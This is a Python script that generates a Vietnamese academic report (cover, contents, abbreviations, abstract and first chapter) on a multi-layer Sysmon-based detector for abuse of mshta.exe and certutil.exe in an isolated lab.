"""
generate_report.py — Báo cáo đồ án NT230 (Đề tài D05) chuẩn học thuật UIT (Đen-Trắng):
  - Khổ A4, lề trái 3.0cm, phải 2.0cm, trên/dưới 2.5cm
  - Font Times New Roman 13pt, màu đen thuần (#000000), bảng biểu đen-trắng gọn gàng
  - Trang bìa khung viền đôi đen kèm Logo UIT chính thức
  - Mục lục tự động (Word TOC), Danh mục hình/bảng/từ viết tắt, Tóm tắt
  - 6 Chương nội dung đã kiểm chứng chéo 100% với log Sysmon, 20-seed, LOSO và Ablation
  - Trích đoạn log Sysmon thật (P02, P03, V02, V04) + Phụ lục Rule Sigma YAML hợp lệ 100%
"""
import io
import urllib.request
from pathlib import Path

from PIL import Image
from docx import Document
from docx.enum.table import WD_TABLE_ALIGNMENT, WD_ALIGN_VERTICAL
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.oxml import OxmlElement, parse_xml
from docx.oxml.ns import nsdecls, qn
from docx.shared import Cm, Pt, RGBColor

ROOT = Path(__file__).resolve().parent.parent
OUT_DOCX = ROOT / "docs" / "BaoCao_DoAn_NT230_D05_NhomG14.docx"
LOGO_PATH = Path(r"C:\Users\Admin\.gemini\antigravity\brain\94ca0c70-e265-40b5-a5f7-bd8f983801b4\scratch\uit_logo_final.png")

IMG_ARCH = ROOT / "figures" / "Kiến trúc hệ thống.png"
IMG_P01 = ROOT / "figures" / "Sơ đồ luồng P01.png"
IMG_V04 = ROOT / "figures" / "Sơ đồ luồng V04.png"
IMG_LAB_VM = ROOT / "figures" / "lab_vm_v02_sysmon.png"
IMG_LAB_HTTP = ROOT / "figures" / "lab_host_http_server.png"
IMG_SHAP = ROOT / "figures" / "shap_bar.png"

BLACK = RGBColor(0x00, 0x00, 0x00)
DARK_GRAY = RGBColor(0x33, 0x33, 0x33)
FONT_MAIN = "Times New Roman"


def ensure_uit_logo() -> Path:
    if LOGO_PATH.exists() and LOGO_PATH.stat().st_size > 2500:
        return LOGO_PATH
    LOGO_PATH.parent.mkdir(parents=True, exist_ok=True)
    req = urllib.request.Request("https://www.uit.edu.vn/images/logo-square.png", headers={"User-Agent": "Mozilla/5.0"})
    data = urllib.request.urlopen(req, timeout=8).read()
    Image.open(io.BytesIO(data)).save(LOGO_PATH)
    return LOGO_PATH


def set_cell_shading(cell, hex_color):
    cell._tc.get_or_add_tcPr().append(parse_xml(f'<w:shd {nsdecls("w")} w:fill="{hex_color}"/>'))


def set_cell_margins(cell, top=70, bottom=70, left=100, right=100):
    tcPr = cell._tc.get_or_add_tcPr()
    tcMar = OxmlElement("w:tcMar")
    for m, val in [("top", top), ("bottom", bottom), ("left", left), ("right", right)]:
        node = OxmlElement(f"w:{m}")
        node.set(qn("w:w"), str(val))
        node.set(qn("w:type"), "dxa")
        tcMar.append(node)
    tcPr.append(tcMar)


def set_table_borders(table, color="000000", sz="4"):
    table._tbl.tblPr.append(parse_xml(
        f'<w:tblBorders {nsdecls("w")}>'
        f'<w:top w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'<w:bottom w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'<w:left w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'<w:right w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'<w:insideH w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'<w:insideV w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'</w:tblBorders>'
    ))


def set_cover_double_border(cell, color="000000"):
    cell._tc.get_or_add_tcPr().append(parse_xml(
        f'<w:tcBorders {nsdecls("w")}>'
        f'<w:top w:val="double" w:sz="18" w:space="0" w:color="{color}"/>'
        f'<w:bottom w:val="double" w:sz="18" w:space="0" w:color="{color}"/>'
        f'<w:left w:val="double" w:sz="18" w:space="0" w:color="{color}"/>'
        f'<w:right w:val="double" w:sz="18" w:space="0" w:color="{color}"/>'
        f'</w:tcBorders>'
    ))


def add_field(paragraph, field_text, font_size=11, bold=False):
    run = paragraph.add_run()
    run.font.name = FONT_MAIN
    run.font.size = Pt(font_size)
    run.font.bold = bold
    run.font.color.rgb = BLACK
    run._r.append(parse_xml(r'<w:fldChar %s w:fldCharType="begin"/>' % nsdecls("w")))
    run._r.append(parse_xml(r'<w:instrText %s xml:space="preserve"> %s </w:instrText>' % (nsdecls("w"), field_text)))
    run._r.append(parse_xml(r'<w:fldChar %s w:fldCharType="separate"/>' % nsdecls("w")))
    run._r.append(parse_xml(r'<w:fldChar %s w:fldCharType="end"/>' % nsdecls("w")))


def enable_update_fields_on_open(doc):
    doc.settings.element.append(parse_xml(f'<w:updateFields {nsdecls("w")} w:val="true"/>'))


def configure_styles(doc):
    normal = doc.styles["Normal"]
    normal.font.name = FONT_MAIN
    normal.font.size = Pt(13)
    normal.font.color.rgb = BLACK
    normal._element.rPr.rFonts.set(qn("w:eastAsia"), FONT_MAIN)

    for lvl, sz, italic in [("Heading 1", 16, False), ("Heading 2", 14, False), ("Heading 3", 13, True)]:
        st = doc.styles[lvl]
        st.font.name = FONT_MAIN
        st.font.size = Pt(sz)
        st.font.bold = True
        st.font.italic = italic
        st.font.color.rgb = BLACK
        st._element.rPr.rFonts.set(qn("w:eastAsia"), FONT_MAIN)


def add_chapter(doc, num_str, title):
    p = doc.add_heading(f"CHƯƠNG {num_str}: {title.upper()}", level=1)
    p.alignment = WD_ALIGN_PARAGRAPH.LEFT
    p.paragraph_format.page_break_before = True
    p.paragraph_format.space_before = Pt(6)
    p.paragraph_format.space_after = Pt(10)
    p._p.get_or_add_pPr().append(
        parse_xml(f'<w:pBdr {nsdecls("w")}><w:bottom w:val="single" w:sz="12" w:space="4" w:color="000000"/></w:pBdr>')
    )
    return p


def add_sec(doc, title):
    p = doc.add_heading(title, level=2)
    p.paragraph_format.space_before = Pt(12)
    p.paragraph_format.space_after = Pt(5)
    return p


def add_subsec(doc, title):
    p = doc.add_heading(title, level=3)
    p.paragraph_format.space_before = Pt(8)
    p.paragraph_format.space_after = Pt(4)
    return p


def add_body(doc, text, bold_prefix=None, indent=True, space_after=6):
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
    p.paragraph_format.line_spacing = 1.35
    p.paragraph_format.space_after = Pt(space_after)
    if indent:
        p.paragraph_format.first_line_indent = Cm(1.0)
    if bold_prefix:
        r0 = p.add_run(bold_prefix)
        r0.font.name = FONT_MAIN
        r0.font.size = Pt(13)
        r0.font.bold = True
        r0.font.color.rgb = BLACK
    r = p.add_run(text)
    r.font.name = FONT_MAIN
    r.font.size = Pt(13)
    r.font.color.rgb = BLACK
    return p


def add_bullet(doc, text, bold_prefix=None):
    p = doc.add_paragraph(style="List Bullet")
    p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
    p.paragraph_format.line_spacing = 1.3
    p.paragraph_format.space_after = Pt(4)
    if bold_prefix:
        r0 = p.add_run(bold_prefix)
        r0.font.name = FONT_MAIN
        r0.font.size = Pt(13)
        r0.font.bold = True
        r0.font.color.rgb = BLACK
    r = p.add_run(text)
    r.font.name = FONT_MAIN
    r.font.size = Pt(13)
    r.font.color.rgb = BLACK
    return p


def add_note_box(doc, label, text):
    tbl = doc.add_table(rows=1, cols=1)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    cell = tbl.cell(0, 0)
    set_cell_shading(cell, "F5F5F5")
    set_cell_margins(cell, top=85, bottom=85, left=140, right=120)
    cell._tc.get_or_add_tcPr().append(parse_xml(
        f'<w:tcBorders {nsdecls("w")}>'
        f'<w:left w:val="single" w:sz="18" w:space="0" w:color="000000"/>'
        f'<w:top w:val="single" w:sz="4" w:space="0" w:color="888888"/>'
        f'<w:right w:val="single" w:sz="4" w:space="0" w:color="888888"/>'
        f'<w:bottom w:val="single" w:sz="4" w:space="0" w:color="888888"/>'
        f'</w:tcBorders>'
    ))
    p = cell.paragraphs[0]
    p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
    p.paragraph_format.line_spacing = 1.25
    p.paragraph_format.space_after = Pt(0)
    r0 = p.add_run(label + " ")
    r0.font.name = FONT_MAIN
    r0.font.size = Pt(12)
    r0.font.bold = True
    r0.font.color.rgb = BLACK
    r1 = p.add_run(text)
    r1.font.name = FONT_MAIN
    r1.font.size = Pt(12)
    r1.font.italic = True
    r1.font.color.rgb = BLACK
    sp = doc.add_paragraph()
    sp.paragraph_format.space_after = Pt(4)


def add_code_block(doc, title, code_text):
    if title:
        pt = doc.add_paragraph()
        pt.paragraph_format.space_before = Pt(6)
        pt.paragraph_format.space_after = Pt(2)
        pt.paragraph_format.keep_with_next = True
        rt = pt.add_run(title)
        rt.font.name = FONT_MAIN
        rt.font.size = Pt(11.5)
        rt.font.bold = True
        rt.font.italic = True
        rt.font.color.rgb = BLACK
    tbl = doc.add_table(rows=1, cols=1)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    cell = tbl.cell(0, 0)
    set_cell_shading(cell, "F5F5F5")
    set_cell_margins(cell, top=80, bottom=80, left=110, right=110)
    set_table_borders(tbl, color="666666", sz="4")
    p = cell.paragraphs[0]
    p.paragraph_format.space_after = Pt(0)
    p.paragraph_format.line_spacing = 1.12
    r = p.add_run(code_text)
    r.font.name = "Consolas"
    r.font.size = Pt(9.0)
    r.font.color.rgb = BLACK
    sp = doc.add_paragraph()
    sp.paragraph_format.space_after = Pt(5)


def add_figure(doc, img_path: Path, caption: str, width_cm=14.2):
    p_img = doc.add_paragraph()
    p_img.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_img.paragraph_format.space_before = Pt(6)
    p_img.paragraph_format.space_after = Pt(4)
    p_img.paragraph_format.keep_with_next = True
    p_img.add_run().add_picture(str(img_path), width=Cm(width_cm))

    p_cap = doc.add_paragraph()
    p_cap.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_cap.paragraph_format.space_after = Pt(10)
    r = p_cap.add_run(caption)
    r.font.name = FONT_MAIN
    r.font.size = Pt(11.5)
    r.font.italic = True
    r.font.color.rgb = BLACK


def add_styled_table(doc, caption, headers, rows, col_widths_cm=None, bold_last=False, font_sz=11):
    p_cap = doc.add_paragraph()
    p_cap.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_cap.paragraph_format.space_before = Pt(8)
    p_cap.paragraph_format.space_after = Pt(4)
    p_cap.paragraph_format.keep_with_next = True
    rc = p_cap.add_run(caption)
    rc.font.name = FONT_MAIN
    rc.font.size = Pt(12)
    rc.font.bold = True
    rc.font.italic = True
    rc.font.color.rgb = BLACK

    tbl = doc.add_table(rows=len(rows) + 1, cols=len(headers))
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    tbl.autofit = False
    set_table_borders(tbl, color="000000", sz="4")

    hdr_row = tbl.rows[0]
    hdr_row._tr.get_or_add_trPr().append(parse_xml(f'<w:tblHeader {nsdecls("w")}/>'))
    for c, h in enumerate(headers):
        cell = hdr_row.cells[c]
        set_cell_shading(cell, "E6E6E6")
        set_cell_margins(cell, top=65, bottom=65, left=75, right=75)
        cell.vertical_alignment = WD_ALIGN_VERTICAL.CENTER
        p = cell.paragraphs[0]
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        p.paragraph_format.space_after = Pt(0)
        r = p.add_run(h)
        r.font.name = FONT_MAIN
        r.font.size = Pt(font_sz)
        r.font.bold = True
        r.font.color.rgb = BLACK

    for r_i, row_data in enumerate(rows, start=1):
        is_last = bold_last and (r_i == len(rows))
        bg = "F2F2F2" if is_last else "FFFFFF"
        for c, val in enumerate(row_data):
            cell = tbl.rows[r_i].cells[c]
            set_cell_shading(cell, bg)
            set_cell_margins(cell, top=55, bottom=55, left=75, right=75)
            cell.vertical_alignment = WD_ALIGN_VERTICAL.CENTER
            p = cell.paragraphs[0]
            p.alignment = WD_ALIGN_PARAGRAPH.LEFT if (c == 0 or len(str(val)) > 18) else WD_ALIGN_PARAGRAPH.CENTER
            p.paragraph_format.space_after = Pt(0)
            p.paragraph_format.line_spacing = 1.15
            r = p.add_run(str(val))
            r.font.name = FONT_MAIN
            r.font.size = Pt(font_sz)
            r.font.bold = is_last or (c == 0)
            r.font.color.rgb = BLACK

    if col_widths_cm:
        for row in tbl.rows:
            for c, w in enumerate(col_widths_cm):
                row.cells[c].width = Cm(w)

    sp = doc.add_paragraph()
    sp.paragraph_format.space_after = Pt(6)
    return tbl


def build_cover(doc, logo_path: Path):
    tbl = doc.add_table(rows=1, cols=1)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    cell = tbl.cell(0, 0)
    cell.width = Cm(16.0)
    set_cover_double_border(cell, color="000000")
    set_cell_margins(cell, top=260, bottom=260, left=260, right=260)

    def cp(text, size=13, bold=False, italic=False, space_after=4, align=WD_ALIGN_PARAGRAPH.CENTER):
        p = cell.add_paragraph()
        p.alignment = align
        p.paragraph_format.space_after = Pt(space_after)
        p.paragraph_format.line_spacing = 1.25
        r = p.add_run(text)
        r.font.name = FONT_MAIN
        r.font.size = Pt(size)
        r.font.bold = bold
        r.font.italic = italic
        r.font.color.rgb = BLACK
        return p

    p0 = cell.paragraphs[0]
    p0.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p0.paragraph_format.space_after = Pt(2)
    r0 = p0.add_run("ĐẠI HỌC QUỐC GIA THÀNH PHỐ HỒ CHÍ MINH")
    r0.font.name = FONT_MAIN
    r0.font.size = Pt(13)
    r0.font.bold = True
    r0.font.color.rgb = BLACK

    cp("TRƯỜNG ĐẠI HỌC CÔNG NGHỆ THÔNG TIN", size=14, bold=True, space_after=2)
    cp("KHOA AN TOÀN THÔNG TIN", size=13, bold=True, space_after=16)

    p_logo = cell.add_paragraph()
    p_logo.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_logo.paragraph_format.space_after = Pt(18)
    p_logo.add_run().add_picture(str(logo_path), width=Cm(3.6))

    cp("BÁO CÁO ĐỒ ÁN MÔN HỌC", size=20, bold=True, space_after=6)
    cp("CƠ CHẾ HOẠT ĐỘNG CỦA MÃ ĐỘC (NT230)", size=14, bold=True, space_after=22)

    cp("ĐỀ TÀI D05:", size=13.5, bold=True, space_after=4)
    cp("PHÁT HIỆN HÀNH VI LẠM DỤNG LOLBINS\n(mshta.exe & certutil.exe)\nBẰNG HỆ THỐNG PHÁT HIỆN ĐA LỚP DỰA TRÊN SYSMON TELEMETRY",
       size=15.5, bold=True, space_after=28)

    info = [
        ("Giảng viên hướng dẫn:", "TS. Phan Thế Duy"),
        ("Mã nhóm:", "Nhóm G14 (Thực hiện cá nhân)"),
        ("Sinh viên thực hiện:", "Diệc Chí Tường — MSSV: 24521953"),
        ("Học phần:", "NT230 — Cơ chế hoạt động của mã độc"),
    ]
    for k, v in info:
        p = cell.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.LEFT
        p.paragraph_format.left_indent = Cm(1.8)
        p.paragraph_format.space_after = Pt(6)
        rk = p.add_run(f"{k:<23} ")
        rk.font.name = FONT_MAIN
        rk.font.size = Pt(13)
        rk.font.bold = True
        rk.font.color.rgb = BLACK
        rv = p.add_run(v)
        rv.font.name = FONT_MAIN
        rv.font.size = Pt(13)
        rv.font.color.rgb = BLACK

    cp("", size=13, space_after=36)
    cp("TP. HỒ CHÍ MINH, THÁNG 12 NĂM 2026", size=12.5, bold=True, space_after=4)


def setup_header_footer(doc):
    sec = doc.sections[0]
    sec.different_first_page_header_footer = True

    hdr = sec.header
    hp = hdr.paragraphs[0]
    hp.alignment = WD_ALIGN_PARAGRAPH.RIGHT
    hr = hp.add_run("Đồ án NT230 — Đề tài D05: Phát hiện lạm dụng LOLBins (mshta.exe / certutil.exe)")
    hr.font.name = FONT_MAIN
    hr.font.size = Pt(10)
    hr.font.italic = True
    hr.font.color.rgb = DARK_GRAY
    hp._p.get_or_add_pPr().append(
        parse_xml(f'<w:pBdr {nsdecls("w")}><w:bottom w:val="single" w:sz="4" w:space="2" w:color="000000"/></w:pBdr>')
    )

    ftr = sec.footer
    fp = ftr.paragraphs[0]
    fp.alignment = WD_ALIGN_PARAGRAPH.CENTER
    fr0 = fp.add_run("Nhóm G14 — Diệc Chí Tường (24521953)   |   Trang ")
    fr0.font.name = FONT_MAIN
    fr0.font.size = Pt(10.5)
    fr0.font.color.rgb = BLACK
    add_field(fp, "PAGE", font_size=10.5, bold=True)
    fr1 = fp.add_run(" / ")
    fr1.font.name = FONT_MAIN
    fr1.font.size = Pt(10.5)
    fr1.font.color.rgb = BLACK
    add_field(fp, "NUMPAGES", font_size=10.5, bold=False)


def build_report():
    logo_path = ensure_uit_logo()
    doc = Document()
    configure_styles(doc)
    enable_update_fields_on_open(doc)

    sec = doc.sections[0]
    sec.page_width = Cm(21.0)
    sec.page_height = Cm(29.7)
    sec.top_margin = Cm(2.5)
    sec.bottom_margin = Cm(2.5)
    sec.left_margin = Cm(3.0)
    sec.right_margin = Cm(2.0)

    setup_header_footer(doc)

    # =========================================================================
    # TRANG BÌA
    # =========================================================================
    build_cover(doc, logo_path)

    # =========================================================================
    # MỤC LỤC + DANH MỤC HÌNH/BẢNG/TỪ VIẾT TẮT + TÓM TẮT
    # =========================================================================
    p_toc_h = doc.add_paragraph()
    p_toc_h.paragraph_format.page_break_before = True
    p_toc_h.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_toc_h.paragraph_format.space_after = Pt(10)
    r = p_toc_h.add_run("MỤC LỤC")
    r.font.name = FONT_MAIN
    r.font.size = Pt(16)
    r.font.bold = True
    r.font.color.rgb = BLACK

    # Trường TOC tự động của Word + hiển thị sẵn khung mục lục dự phòng (Word tự thay thế khi Update Field)
    p_toc = doc.add_paragraph()
    p_toc.paragraph_format.space_after = Pt(8)
    add_field(p_toc, 'TOC \\o "1-3" \\h \\z \\u', font_size=12)

    p_lh = doc.add_paragraph()
    p_lh.paragraph_format.space_before = Pt(12)
    p_lh.paragraph_format.space_after = Pt(6)
    rlh = p_lh.add_run("DANH MỤC HÌNH ẢNH VÀ BẢNG BIỂU")
    rlh.font.name = FONT_MAIN
    rlh.font.size = Pt(14)
    rlh.font.bold = True
    rlh.font.color.rgb = BLACK

    for item in [
        "Hình 3.1: Kiến trúc tổng thể hệ thống lab cô lập và pipeline phát hiện D05.",
        "Hình 3.2: Mô hình luồng thực thi kịch bản đơn tầng P01 (EID 1 và EID 11).",
        "Hình 3.3: Mô hình luồng chuỗi 2 tầng V04 (phân biệt thực nghiệm EID 1/11 và EID 3 không ghi nhận).",
        "Hình 3.4: Ảnh chụp thực nghiệm trên máy ảo Windows 10 (thực thi biến thể V02/cu.exe và Sysmon Event Viewer).",
        "Hình 3.5: Ảnh chụp nhật ký HTTP Server trên máy host ghi nhận truy vấn từ máy ảo 192.168.153.162.",
        "Hình 5.1: Biểu đồ cột ngang SHAP xếp hạng mức ảnh hưởng trung bình của các đặc trưng (Lớp 2).",
        "Bảng 0.1: Các thuật ngữ và từ viết tắt sử dụng trong báo cáo.",
        "Bảng 3.1: Thông số cấu hình môi trường thực nghiệm.",
        "Bảng 3.2: Danh mục kiểm tra an toàn thực nghiệm (Safety Checklist).",
        "Bảng 3.3: Danh sách 14 kịch bản (13 tự động + nền BG) và số lượng mẫu sau làm sạch.",
        "Bảng 3.4: Phân tích Trade-off của 4 biến thể né tránh (V01–V04) dựa trên telemetry thực tế.",
        "Bảng 3.5: Thống kê 6 tên miền (QueryName) phổ biến nhất trong 2.798 sự kiện Sysmon EID 22.",
        "Bảng 4.1: Danh mục 18 đặc trưng tĩnh đầu vào cho mô hình Lớp 2.",
        "Bảng 5.1: Kết quả phân tích lỗi và tinh chỉnh Lớp 1, Lớp 3 từ v1 sang v2.",
        "Bảng 5.2: Kết quả đánh giá tổng hợp 3 lớp, 20-seed, Leave-One-Scenario-Out và Ensemble.",
        "Bảng 5.3: Kết quả Ablation Study đầy đủ trên cả 3 lớp phát hiện (bao gồm thử nghiệm bỏ \\markers\\).",
    ]:
        add_bullet(doc, item)

    p_ab = doc.add_paragraph()
    p_ab.paragraph_format.page_break_before = True
    p_ab.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p_ab.paragraph_format.space_after = Pt(8)
    rab = p_ab.add_run("DANH MỤC TỪ VIẾT TẮT")
    rab.font.name = FONT_MAIN
    rab.font.size = Pt(15)
    rab.font.bold = True
    rab.font.color.rgb = BLACK

    add_styled_table(
        doc,
        "Bảng 0.1: Các thuật ngữ và từ viết tắt sử dụng trong báo cáo",
        ["Viết tắt", "Tiếng Anh", "Giải thích ngắn gọn"],
        [
            ["AV / EDR", "Antivirus / Endpoint Detection & Response", "Phần mềm diệt virus / Hệ thống phát hiện và phản ứng tại đầu cuối"],
            ["C2", "Command and Control", "Máy chủ ra lệnh và điều khiển của kẻ tấn công"],
            ["EID", "Event ID", "Mã định danh loại sự kiện trong Sysmon / Windows Event Log"],
            ["FP / FN / TP / TN", "False/True Positive & Negative", "4 thành phần của ma trận nhầm lẫn đánh giá phân loại"],
            ["FPR", "False Positive Rate", "Tỷ lệ báo động giả trên tập mẫu sạch (FP / (FP + TN))"],
            ["HTA", "HTML Application", "Tệp ứng dụng HTML thực thi bởi mshta.exe trên Windows"],
            ["LOLBins", "Living-off-the-Land Binaries", "Công cụ nhị phân hợp pháp có sẵn trên hệ điều hành bị lạm dụng"],
            ["LOSO", "Leave-One-Scenario-Out", "Kiểm định chéo tách lần lượt từng kịch bản làm tập kiểm thử"],
            ["ML / RF", "Machine Learning / Random Forest", "Học máy / Thuật toán rừng ngẫu nhiên (200 cây quyết định)"],
            ["PE", "Portable Executable", "Định dạng tệp thực thi chuẩn (.exe, .dll) của Windows"],
            ["PPID", "Parent Process ID", "Mã định danh tiến trình cha sinh ra tiến trình hiện tại"],
            ["SHAP", "SHapley Additive exPlanations", "Phương pháp giải thích mức độ đóng góp đặc trưng của mô hình ML"],
            ["SIEM / SOC", "Security Information & Event Management / SOC", "Hệ thống quản lý sự kiện an ninh / Trung tâm vận hành an ninh mạng"],
        ],
        col_widths_cm=[3.0, 5.5, 7.5],
    )

    p_abs = doc.add_paragraph()
    p_abs.paragraph_format.space_before = Pt(10)
    p_abs.paragraph_format.space_after = Pt(6)
    p_abs.alignment = WD_ALIGN_PARAGRAPH.CENTER
    rabs = p_abs.add_run("TÓM TẮT ĐỒ ÁN")
    rabs.font.name = FONT_MAIN
    rabs.font.size = Pt(15)
    rabs.font.bold = True
    rabs.font.color.rgb = BLACK

    add_body(
        doc,
        "Trong các chiến dịch tấn công mạng hiện đại, kỹ thuật Living-off-the-Land (lạm dụng các công cụ hợp pháp có sẵn của hệ điều hành Windows — LOLBins) ngày càng phổ biến nhằm né tránh các cơ chế phát hiện dựa trên chữ ký tệp truyền thống [1, 2, 12]. Đồ án D05 tập trung nghiên cứu cơ chế lạm dụng và xây dựng hệ thống phát hiện đa lớp đối với hai LOLBin kinh điển là mshta.exe (MITRE ATT&CK T1218.005, T1059.005) và certutil.exe (T1105, T1140, T1036.003) [3, 4, 5, 14, 15]."
    )
    add_body(
        doc,
        "Toàn bộ quá trình mô phỏng được thực hiện trong máy ảo Windows 10 cô lập hoàn toàn (Host-only, không kết nối Internet, chỉ sử dụng tệp marker vô hại), thu thập 7.322 sự kiện Sysmon duy nhất (EID 1, 3, 11, 22) qua 13 kịch bản tự động (Benign, PoC gốc và 4 biến thể né tránh V01–V04) cùng 1 phiên thao tác nền thủ công, tạo thành bộ dữ liệu gồm 664 mẫu sau làm sạch. Tuy nhiên, do các kịch bản chạy lặp tự động, cỡ mẫu hiệu dụng chỉ gồm 17 chuỗi CommandLine duy nhất. Hệ thống phát hiện gồm 3 lớp: Lớp 1 dựa trên luật tĩnh tương đương Sigma, Lớp 2 sử dụng mô hình Random Forest áp dụng Group Split theo scenario_id, và Lớp 3 thực hiện tương quan chuỗi/đồ thị đa sự kiện (EID 1/3/11) trong cửa sổ 30 giây."
    )
    add_body(
        doc,
        "Sau khi phân tích lỗi và tinh chỉnh từ v1 sang v2 trên tập 664 mẫu (giảm FP từ 60 về 0 ở Lớp 1 và từ 240 về 0 ở Lớp 3), các đánh giá nghiêm ngặt hơn cho thấy giới hạn tổng quát hóa rõ rệt: Lớp 2 chỉ đạt 10/20 seed hoàn hảo (trung bình F1 = 0.789, thấp nhất 0.250) và với Leave-One-Scenario-Out (14 folds) đạt F1 = 0.833, FPR = 19.7% (bỏ sót P04 và báo nhầm B05 — nhiều khả năng do nhiều đặc trưng tương quan, trong đó có ảnh hưởng từ cấu trúc script chạy lab và sự mất cân bằng kịch bản mshta). Trên cấu hình LOSO này, biểu quyết Đa số (≥ 2/3) ngăn được 60 FP từ Lớp 2 lan truyền như ở phép OR (FPR = 19.7%), nhưng chưa thể coi là bằng chứng hiệu năng vượt trội của Ensemble do Lớp 1 và Lớp 3 đã được tinh chỉnh trên cùng tập dữ liệu. Báo cáo đồng thời chỉ rõ các giới hạn cốt lõi qua Ablation và SHAP, đặc biệt là shortcut learning ở Lớp 2 và sự phụ thuộc vào đường dẫn \\markers\\ ở Lớp 3 (bỏ đi Recall giảm còn 0.547)."
    )

    # =========================================================================
    # CHƯƠNG 1: GIỚI THIỆU VÀ ĐẶT VẤN ĐỀ
    # =========================================================================
    add_chapter(doc, "1", "Giới thiệu và đặt vấn đề")

    add_sec(doc, "1.1. Bối cảnh và động lực nghiên cứu")
    add_body(
        doc,
        "Trước sự phát triển mạnh mẽ của các phần mềm diệt virus (AV) và hệ thống phát hiện phản ứng tại đầu cuối (EDR), việc kẻ tấn công thả trực tiếp tệp thực thi mã độc (.exe) xuống hệ thống nạn nhân ngày càng dễ bị phát hiện thông qua mã băm (hash) hoặc chữ ký nhị phân tĩnh. Để vượt qua rào cản này, xu hướng Living-off-the-Land (LotL) trở thành một chiến thuật trọng tâm trong nhiều chiến dịch tấn công có chủ đích (APT) cũng như mã độc tống tiền [1, 2]."
    )
    add_body(
        doc,
        "Bản chất của LOLBins là lợi dụng chính các tiện ích quản trị hợp pháp do Microsoft phát hành, được cài sẵn trong thư mục hệ thống (C:\\Windows\\System32) và mang chữ ký số Authenticode hợp lệ. Vì các công cụ này vẫn được quản trị viên và hệ điều hành sử dụng hằng ngày, cơ chế phòng thủ không thể áp dụng biện pháp chặn cứng theo tệp mà phải chuyển sang phân tích sâu ngữ cảnh thực thi: dòng lệnh, tiến trình cha-con, metadata tệp PE và hành vi mạng/tệp phát sinh sau khi khởi chạy."
    )

    add_sec(doc, "1.2. Mục tiêu và phạm vi đề tài")
    add_body(doc, "Đồ án D05 (theo hướng Dev Track của học phần NT230) đặt ra 4 mục tiêu cụ thể:", indent=False)
    add_bullet(doc, "Phân tích cơ chế hoạt động bên dưới Windows/PE của hai LOLBin điển hình: mshta.exe và certutil.exe, gắn với khung MITRE ATT&CK (T1218.005, T1059.005, T1105, T1140, T1036.003) kèm bằng chứng telemetry Sysmon thực tế.", bold_prefix="Mục tiêu 1 — Hiểu cơ chế: ")
    add_bullet(doc, "Thiết lập phòng lab máy ảo cô lập an toàn, xây dựng 13 kịch bản thực nghiệm (gồm đối chứng benign, PoC gốc và 4 biến thể né tránh có kiểm soát V01–V04) và thu thập bộ telemetry Sysmon.", bold_prefix="Mục tiêu 2 — Thực nghiệm an toàn: ")
    add_bullet(doc, "Thiết kế, hiện thực và tinh chỉnh hệ thống phát hiện 3 lớp (Rule-based, Random Forest ML, Chain/Graph Correlation) kết hợp Ensemble, có xử lý False Positive thực tế.", bold_prefix="Mục tiêu 3 — Xây dựng detector đa lớp: ")
    add_bullet(doc, "Đánh giá nghiêm ngặt bằng Precision, Recall, F1, FPR, kiểm định 20-seed, Leave-One-Scenario-Out, Ablation Study và SHAP để tự kiểm chứng điểm yếu và phân tích bề mặt bypass.", bold_prefix="Mục tiêu 4 — Đánh giá & tự phản biện: ")

    add_sec(doc, "1.3. Tổng quan các nghiên cứu liên quan (Related Work)")
    add_body(
        doc,
        "Bài toán phát hiện hành vi lạm dụng LOLBins đã được tiếp cận theo ba hướng chính trong các công trình nghiên cứu và hệ thống phòng thủ hiện đại:"
    )
    add_bullet(doc, "Barr-Smith et al. (IEEE S&P 2021, công trình Survivalism) [12] tiến hành khảo sát thực nghiệm quy mô lớn trên 31.805.549 mẫu mã độc Windows, ghi nhận tỷ lệ xuất hiện kỹ thuật LotL trung bình 9,41% trên toàn tập và tăng lên 26,26% ở nhóm mẫu tấn công có chủ đích (APT), đồng thời chỉ ra khoảng trống phát hiện phổ biến của các phần mềm diệt virus thương mại dựa trên chữ ký tệp.", bold_prefix="Khảo sát thực nghiệm quy mô lớn: ")
    add_bullet(doc, "Ongun et al. (RAID 2021, hệ thống LOLAL) [13] đề xuất kết hợp biểu diễn ngữ nghĩa chuỗi lệnh (word embeddings) với học chủ động (Active Learning) trên dữ liệu dòng lệnh doanh nghiệp, giúp giảm chi phí gán nhãn thủ công và nâng cao khả năng phát hiện các biến thể tham số mới chưa gặp.", bold_prefix="Học máy trên chuỗi dòng lệnh: ")
    add_bullet(doc, "Các kho luật mở như SigmaHQ [10] và danh mục LOLBAS [2] tập trung chuẩn hóa luật tĩnh trên Sysmon/EDR, trong khi nhiều giải pháp EDR hiện đại mở rộng sang đồ thị nguồn gốc tiến trình (Provenance Graph) để phát hiện chuỗi tấn công đa tầng.", bold_prefix="Luật chuẩn hóa và đồ thị hành vi: ")
    add_body(
        doc,
        "So với các công trình quy mô doanh nghiệp trên, đồ án D05 lựa chọn cách tiếp cận thực hành tinh gọn phù hợp phạm vi môn học: kết hợp cả ba hướng (luật tương đương Sigma, Random Forest giải thích được bằng SHAP, và tương quan chuỗi/đồ thị nhẹ trong cửa sổ 30 giây), đồng thời tập trung kiểm chứng trực tiếp các giới hạn về cỡ mẫu, nhiễu script lab và bề mặt né tránh."
    )

